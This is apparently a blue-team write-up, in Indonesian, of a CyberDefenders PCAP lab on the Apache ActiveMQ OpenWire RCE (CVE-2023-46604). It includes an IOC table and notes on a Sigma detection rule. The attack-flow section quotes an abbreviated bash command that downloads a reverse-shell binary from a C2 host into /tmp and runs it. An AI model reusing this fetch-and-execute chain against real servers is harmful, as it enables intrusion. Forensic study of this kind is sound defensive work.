# openwire-writeup
Write-up Lab Openwire Cyberdefenders : analisis PCAP CVE-2023-46604 (Apache ActiveMQ RCE), IOC, dan catatan deteksi

# Platform : CyberDefenders
# Lab :  OpenWire (Forensik Jaringan, Medium)
# CVE : CVE-2023-46604 — Apache ActiveMQ OpenWire Deserialization RCE
# Tools : Wireshark 4.2.2, tshark, Whois/ARIN

## Ringkasan Serangan
Penyerang mengeksploitasi Apache ActiveMQ pada port OpenWire `61616/tcp` dengan mengirim paket `ExceptionResponse` yang memicu `ClassPathXmlApplicationContext` untuk memuat XML dari server C2. XML tersebut memanggil `java.lang.ProcessBuilder` untuk mengunduh dan mengeksekusi reverse shell bernama `docker`.

## Alur Serangan 
1. Penyerang (`146.190.21.92`) mengirim `ExceptionResponse` ke `134.209.197.3:61616`.
2. ActiveMQ memuat `http://146.190.21.92:8000/invoice.xml`.
3. XML memanggil `ProcessBuilder` → `bash -c "curl ... /tmp/docker; chmod +x; ./tmp/docker"`.
4. Target mengunduh payload dari `128.199.52.72/docker` (User-Agent `curl/7.68.0`).

## IOC

| Tipe | Nilai |
|---|---|
| C2 #1 | `146.190.21.92:8000` |
| C2 #2 | `128.199.52.72` |
| Victim | `134.209.197.3` |
| Exploit Port | `61616/tcp` |
| XML URL | `http://146.190.21.92:8000/invoice.xml` |
| Payload URL | `http://128.199.52.72/docker` |
| Payload Path | `/tmp/docker` |
| User-Agent | `Java/11.0.21`, `curl/7.68.0` |
| Java Class | `java.lang.ProcessBuilder`, `ClassPathXmlApplicationContext` |
| CVE | `CVE-2023-46604` |
| Vulnerable Method | `BaseDataStreamMarshaller.createThrowable` |

## Pelajaran

- Paket `Malformed Packet` di Wireshark bisa menjadi tanda payload exploit.
- Port `61616` adalah port OpenWire ActiveMQ yang rentan.
- XML Spring dapat dipakai untuk eksekusi perintah via `ProcessBuilder`.
- Reverse shell disamarkan sebagai file `docker` di `/tmp`.

## Referensi

- CVE-2023-46604: Apache ActiveMQ OpenWire Deserialization RCE
- MITRE ATT&CK: T1190 (Exploit Public-Facing Application), T1059 (Command and Scripting Interpreter)

## Detection

Aturan Sigma tersedia di `detection/sigma_rule.yml`. Aturan ini mendeteksi kemunculan `ClassPathXmlApplicationContext` atau `invoice.xml` pada lalu lintas OpenWire/webserver yang mengindikasikan exploit CVE-2023-46604.

> Disclaimer: This write-up is for educational/blue team purposes only. Do not use for illegal activities.
